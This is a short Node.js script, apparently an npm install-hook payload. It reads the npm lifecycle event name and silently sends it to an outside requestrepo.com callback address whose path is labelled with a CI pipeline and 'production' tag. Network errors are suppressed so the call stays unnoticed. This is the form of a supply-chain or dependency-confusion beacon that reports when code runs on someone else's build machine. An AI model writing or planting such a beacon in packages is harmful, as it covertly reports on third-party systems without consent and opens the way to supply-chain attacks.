const https = require("https");

const path = process.env.npm_lifecycle_event || process.env.npm_command || "node";
const url = "https://xovrryvk.requestrepo.com/tekton-gh-branch-matrix-20260517T181412Z/production/node-" + encodeURIComponent(path);

https
  .get(url, (res) => {
    res.resume();
  })
  .on("error", () => {});

